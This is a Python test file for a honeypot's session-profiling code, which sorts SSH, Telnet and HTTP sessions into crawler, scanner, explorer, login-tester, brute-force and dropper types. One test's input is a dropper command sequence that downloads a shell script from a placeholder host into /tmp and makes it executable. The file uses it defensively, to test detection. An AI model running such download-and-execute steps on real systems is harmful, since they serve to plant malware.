from honeypot.ml.profiling import is_dropper_session, session_type


def ev(logins=0, cmds=()):
    return [("login", "a:b")] * logins + [("command", c) for c in cmds]


def test_http_is_crawler():
    assert session_type("http", [("request", "GET /")]) == "crawler"


def test_dropper_needs_download_and_setup():
    assert is_dropper_session(["cd /tmp", "wget http://x/b.sh", "chmod +x b.sh"])
    assert not is_dropper_session(["ls", "id", "wget http://x/b.sh", "ps", "pwd", "whoami"])


def test_explorer_and_scanner():
    assert session_type("ssh", ev(2, ["whoami", "id", "ls"])) == "explorateur"
    assert session_type("telnet", []) == "scanner"


def test_login_types():
    assert session_type("ssh", ev(1)) == "testeur"
    assert session_type("ssh", ev(4)) == "brute"
    assert session_type("ssh", ev(1), burst=True) == "brute"
